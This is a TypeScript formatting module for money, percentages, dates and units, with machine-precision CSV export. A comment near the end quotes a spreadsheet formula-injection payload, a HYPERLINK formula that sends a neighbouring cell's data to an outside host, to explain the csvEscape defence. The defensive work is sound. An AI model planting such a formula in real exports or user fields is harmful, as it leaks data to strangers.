/* fmt-v0 — the number-formatting contract. PRD §2.11; plan Invariant 17.
   Inherited from İşler/TnE/website/lib/fmt.ts and extended for the app:
     · input is `Decimal | string`, never a JavaScript number (money is never a float)
     · `money(v, currency)` renders `$1,250,000.00` and `TRY 1,250,000.00` (ADR-06)
     · a wider `Unit` union, `range()`, `machine()` and `display()`

   "One module, and no number is ever formatted anywhere else. A number formatted inline is
   a number that will drift from its twin on another surface, and the two surfaces will
   eventually be in the same meeting."

   THE LOCALE TRAP: the build machine is Turkish and the buyer is not. Turkish locale
   renders 2.190,50 where a US CFO expects 2,190.50. Nothing here touches Intl or the
   ambient locale at all — grouping is done on the decimal string — and the golden test
   runs twice, the second time under LC_ALL=tr_TR.UTF-8, failing on any byte difference.
   ESLint bans toLocaleString / Intl.NumberFormat everywhere else; lint:fmt backs it up. */
import { Decimal, dec, type DecimalLike } from '@/domain/decimal'
import type { DataQuality, SourceKind } from '@/domain/enums'

export const LOCALE = 'en-US' as const

/** U+2212. Rule §2.11.4: a leading minus with a fixed-width glyph, never parentheses,
 *  and never red as the only signal — colour is never the sole carrier of meaning. */
export const MINUS = '−'
/** Rule 7: a null (not yet measured) figure renders an em dash, never 0. */
export const EM_DASH = '—'
/** Rule 7: an unmeasurable figure renders `n/a`, never 0 and never an em dash. */
export const NA = 'n/a'
/** A range separator: en dash with hair spaces on either side. */
export const RANGE_SEP = ' – '

const MONTHS = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec']

export type Currency = 'USD' | 'TRY'

/** Rule 3: the unit is always present, and units are a closed set so a typo cannot
 *  invent one. Money units carry the currency mark themselves. */
export type Unit =
  | 'USD' | 'TRY'
  | '$/M dTok' | 'TRY/M dTok' | '$/GPU-hr' | '$/PTU-mo' | '$/GSU-mo'
  | 'dTPM' | '%' | '×' | 'days' | 'count' | 'per_unit'

export const UNITS: readonly Unit[] = [
  'USD', 'TRY', '$/M dTok', 'TRY/M dTok', '$/GPU-hr', '$/PTU-mo', '$/GSU-mo', 'dTPM', '%', '×', 'days', 'count', 'per_unit',
]

/** Which currency a unit implies, or null for a dimensionless / count unit. */
export function unitCurrency(unit: Unit): Currency | null {
  if (unit === 'USD' || unit.startsWith('$')) return 'USD'
  if (unit === 'TRY' || unit.startsWith('TRY')) return 'TRY'
  return null
}

/** True for units whose value is an amount of money (not a rate). */
export function isMoneyUnit(unit: Unit): unit is 'USD' | 'TRY' {
  return unit === 'USD' || unit === 'TRY'
}

/** Thousands grouping on a digit string. No Intl, no locale, no float. */
function group(intPart: string): string {
  return intPart.replace(/\B(?=(\d{3})+(?!\d))/g, ',')
}

/** Rule 2: precision is a property of the COLUMN, not the value. $2.19 beside $11.06,
 *  never $2.190 beside $11.1. Callers pass the column's decimals; this never guesses.
 *  Rounding is ROUND_HALF_EVEN from domain/decimal. A value that rounds to zero carries
 *  no sign. */
export function num(v: DecimalLike, decimals: number): string {
  if (!Number.isInteger(decimals) || decimals < 0) throw new RangeError(`fmt-v0: decimals must be a non-negative integer, got ${decimals}`)
  const r = dec(v).toDecimalPlaces(decimals)
  const neg = r.isNegative() && !r.isZero()
  const fixed = r.abs().toFixed(decimals)
  const [i, f] = fixed.split('.')
  return (neg ? MINUS : '') + group(i) + (f ? '.' + f : '')
}

/** Money in the display form. ADR-06: USD as `$1,250,000.00`, TRY as the ISO code
 *  `TRY 1,250,000.00` — never ₺, which half of the fonts lack and every US reader
 *  misreads. Rule 8: presentation never mutates the stored value — rounding happens
 *  here, at the last moment, on the way out. */
export function money(v: DecimalLike, currency: Currency, decimals: number): string {
  const r = dec(v).toDecimalPlaces(decimals)
  const neg = r.isNegative() && !r.isZero()
  const body = num(r.abs(), decimals)
  const marked = currency === 'USD' ? `$${body}` : `TRY ${body}`
  return (neg ? MINUS : '') + marked
}

/** Rule §2.11.4: percentages get one decimal by default, unit attached — "and never a
 *  percentage where an absolute number would be checkable." */
export function pct(v: DecimalLike, decimals = 1): string {
  return num(v, decimals) + '%'
}

/** A multiple: `1.20×`. */
export function ratio(v: DecimalLike, decimals = 2): string {
  return num(v, decimals) + '×'
}

/** A count: integers only, so a plain number is accepted here and nowhere else. */
export function count(n: number | DecimalLike): string {
  const d = typeof n === 'number' ? new Decimal(n) : dec(n)
  if (!d.isInteger()) throw new RangeError(`fmt-v0: count must be an integer, got ${d.toString()}`)
  return num(d, 0)
}

/** Rule §2.11.4: `26 Aug 2026`, unambiguous across US and EU readers. Never 08/26/26.
 *  Takes an ISO string, never a Date built at render time. */
export function date(iso: string): string {
  const d = parseZ(iso)
  return `${d.day} ${MONTHS[d.month - 1]} ${d.year}`
}

/** Rule 4: `26 Aug 2026 14:00 UTC`. A price without a time is not a price. */
export function stamp(iso: string): string {
  const d = parseZ(iso)
  return `${date(iso)} ${pad(d.hour)}:${pad(d.minute)} UTC`
}

/** `YYYY-MM-DD` (date-only ISO) → `26 Aug 2026`. For columns that are dates, not instants. */
export function dateOnly(isoDate: string): string {
  const m = /^(\d{4})-(\d{2})-(\d{2})$/.exec(isoDate)
  if (!m) throw new Error(`fmt-v0: dateOnly expects YYYY-MM-DD, got ${JSON.stringify(isoDate)}`)
  return `${+m[3]} ${MONTHS[+m[2] - 1]} ${+m[1]}`
}

const pad = (n: number) => String(n).padStart(2, '0')

/** Parses ISO 8601 that MUST end in Z. Anything else throws: a figure whose timezone is
 *  ambiguous is a figure that cannot be cited. */
export function parseZ(iso: string) {
  const m = /^(\d{4})-(\d{2})-(\d{2})T(\d{2}):(\d{2})(?::(\d{2}))?(?:\.\d+)?Z$/.exec(iso)
  if (!m) {
    throw new Error(
      `fmt-v0: observedAt must be ISO 8601 ending in Z, got ${JSON.stringify(iso)}. ` +
        `A figure without an unambiguous UTC timestamp cannot be published (PRD §2.11 rule 4).`,
    )
  }
  return { year: +m[1], month: +m[2], day: +m[3], hour: +m[4], minute: +m[5], second: m[6] ? +m[6] : 0 }
}

export function isIsoZ(iso: unknown): iso is string {
  return typeof iso === 'string' && /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}(:\d{2})?(\.\d+)?Z$/.test(iso)
}

/** Rule 7: zero, null and unmeasured are visually distinct — `0` · `—` · `n/a`, never all
 *  rendered as 0. A measured zero and an unmeasured field mean opposite things to a CFO. */
export type Value = DecimalLike | null | 'unmeasurable'

export function value(v: Value, decimals: number, kind: 'money' | 'plain' = 'money', currency: Currency = 'USD'): string {
  if (v === 'unmeasurable') return NA
  // The money form keeps its currency mark so the slot reads "$ —" — a price that has not
  // been measured yet, not a missing field.
  if (v === null) return kind === 'money' ? (currency === 'USD' ? `$${EM_DASH}` : `TRY ${EM_DASH}`) : EM_DASH
  return kind === 'money' ? money(v, currency, decimals) : num(v, decimals)
}

/** Two already-formatted ends: `$2.19 – $11.06`. */
export function range(lo: string, hi: string): string {
  return `${lo}${RANGE_SEP}${hi}`
}

/** A value with its unit in display form:
 *    USD/TRY          → `$1,250.00` / `TRY 1,250.00`
 *    $/M dTok         → `$2.19/M dTok`;  TRY/M dTok → `TRY 2.19/M dTok`
 *    %                → `29.0%`;  ×  → `1.20×`;  count → `5`
 *    days, dTPM, per_unit → `28 days`, `1,200 dTPM`, `12.29 per unit`
 *  `signed` prefixes `+` on a positive value (corridor and transfer prices carry a sign). */
export function withUnit(v: Value, unit: Unit, decimals: number, signed = false): string {
  if (v === 'unmeasurable') return NA
  const cur = unitCurrency(unit)
  if (v === null) return value(null, decimals, cur ? 'money' : 'plain', cur ?? 'USD')
  const d = dec(v)
  const plus = signed && d.toDecimalPlaces(decimals).isPositive() && !d.toDecimalPlaces(decimals).isZero() ? '+' : ''
  if (isMoneyUnit(unit)) return plus + money(d, unit, decimals)
  if (cur) {
    // a rate: `$2.19/M dTok`
    const denom = unit.slice(unit.indexOf('/'))
    return plus + money(d, cur, decimals) + denom
  }
  switch (unit) {
    case '%': return plus + pct(d, decimals)
    case '×': return plus + ratio(d, decimals)
    case 'count': return plus + num(d, 0)
    case 'per_unit': return plus + num(d, decimals) + ' per unit'
    default: return plus + num(d, decimals) + ' ' + unit
  }
}

// ── the figure contract ───────────────────────────────────────────────────

/** The minimum a figure must carry to be displayed. `AppObservation` (lib/fmt/figure.ts)
 *  extends it with provenance. */
export type FigureLike = {
  /** Decimal string from numeric(20,6), a Decimal, null (not measured) or 'unmeasurable'. */
  value: Value
  /** For ranges (p10–p90, corridor). */
  valueHigh?: Value
  unit: Unit
  /** Explicit when the unit alone does not say (a `USD` column holding TRY is a bug). */
  currency?: Currency
  /** Constant within a column. Never inferred from the value. */
  decimals: number
  /** ISO 8601, always Z. From the clock service or the stored row, never Date.now(). */
  observedAt: string
  /** PRD §2.4: the data-quality label travels WITH the figure. */
  quality: DataQuality
  /** 0–1. */
  completeness?: number
  /** Rated observations behind the figure. Published prices must carry it (rule 5). */
  n?: number
  /** A published series point. `display()` throws when published and `n` is missing. */
  published?: boolean
  /** ADR-07: only `transacted` is amber; `display()` throws on transacted without `n`. */
  sourceKind?: SourceKind
  /** Corridor / transfer prices: show the sign, U+2212 never parentheses. */
  signed?: boolean
  /** Render the reason instead of the value. */
  suppressed?: { reason: string; show?: string }
}

function guard(f: FigureLike): void {
  parseZ(f.observedAt)
  if (f.published && !f.n) {
    throw new Error(`fmt-v0: a published price must carry n (PRD §2.11 rule 5; got n=${String(f.n)})`)
  }
  if (f.sourceKind === 'transacted' && (f.n === undefined || (f.n === 0 && f.value !== null))) {
    throw new Error(`fmt-v0: a transacted figure must carry n — amber means we saw the transactions (ADR-07)`)
  }
  if (f.currency && unitCurrency(f.unit) && f.currency !== unitCurrency(f.unit)) {
    throw new Error(`fmt-v0: currency ${f.currency} contradicts unit ${f.unit}`)
  }
}

/** The one display string for a figure — web, PDF and the report headline all call this.
 *  Throws rather than renders when the figure cannot prove itself. */
export function display(f: FigureLike): string {
  guard(f)
  if (f.suppressed) return f.suppressed.show ?? f.suppressed.reason
  const lo = withUnit(f.value, f.unit, f.decimals, f.signed)
  if (f.valueHigh === undefined) return lo
  return range(lo, withUnit(f.valueHigh, f.unit, f.decimals, f.signed))
}

/** The machine form: full precision, never rounded, for CSV and JSON. A stored
 *  `2.190000` stays `2.190000`; a Decimal renders every digit it has. */
export type MachineFigure = {
  value: string | null
  value_high?: string | null
  unit: Unit
  currency: Currency | null
  observed_at: string
  data_quality: DataQuality
  /** 0–100 as a string, or null when not measured. */
  completeness_pct: string | null
  n: number | null
  suppressed_reason?: string
}

function raw(v: Value | undefined): string | null {
  if (v === undefined || v === null) return null
  if (v === 'unmeasurable') return NA
  return typeof v === 'string' ? v : v.toFixed()
}

export function machine(f: FigureLike): MachineFigure {
  guard(f)
  const out: MachineFigure = {
    value: f.suppressed ? null : raw(f.value),
    unit: f.unit,
    currency: f.currency ?? unitCurrency(f.unit),
    observed_at: f.observedAt,
    data_quality: f.quality,
    completeness_pct: f.completeness === undefined ? null : new Decimal(f.completeness).times(100).toFixed(),
    n: f.n ?? null,
  }
  if (f.valueHigh !== undefined) out.value_high = f.suppressed ? null : raw(f.valueHigh)
  if (f.suppressed) out.suppressed_reason = f.suppressed.reason
  return out
}

/* A CSV cell that a spreadsheet would run as a FORMULA (SECURITY-R1 SEC-046). Excel, Numbers,
   LibreOffice and Sheets evaluate a cell that begins with `=`, `+`, `-` or `@` — and a leading
   tab or carriage return is stripped before that test by some of them — so a member's display
   name `=HYPERLINK("https://x/?"&A2,"open")` in an audit export became a live link that sent
   the next column to a stranger when the owner opened the file. OWASP's rule: prefix such a
   cell with a single quote, which every one of them shows as text.

   A plain NUMBER is left exactly as it is: `-4.50` and `-1250.5` are figures, `machine()`
   prints negatives with an ASCII hyphen, and the golden `figures.csv` / `report.csv` must not
   move by one byte. "Plain" is the shape fmt-v0's machine form writes — an optional sign,
   digits, an optional fraction, an optional exponent — and nothing else. */
const FORMULA_LEAD = /^[=+\-@\t\r]/
const PLAIN_NUMBER = /^[+-]?\d+(\.\d+)?([eE][+-]?\d+)?$/

/** RFC 4180 field quoting, with formula neutralisation (SEC-046). A cell carrying a separator a
 *  spreadsheet may split on — comma, semicolon (European Excel), tab — a quote or a line break
 *  is quoted. */
export function csvEscape(s: string | null): string {
  if (s === null) return ''
  const safe = FORMULA_LEAD.test(s) && !PLAIN_NUMBER.test(s) ? `'${s}` : s
  return /[",;\t\n\r]/.test(safe) ? `"${safe.replace(/"/g, '""')}"` : safe
}

export const CSV_COLUMNS = ['value', 'value_high', 'unit', 'currency', 'observed_at', 'data_quality', 'completeness_pct', 'n', 'suppressed_reason'] as const

/** One CSV row per figure, machine precision, columns as `CSV_COLUMNS`. */
export function toCsvRow(f: FigureLike): string[] {
  const m = machine(f)
  return [
    csvEscape(m.value),
    csvEscape(m.value_high ?? null),
    csvEscape(m.unit),
    csvEscape(m.currency),
    csvEscape(m.observed_at),
    csvEscape(m.data_quality),
    csvEscape(m.completeness_pct),
    csvEscape(m.n === null ? null : String(m.n)),
    csvEscape(m.suppressed_reason ?? null),
  ]
}
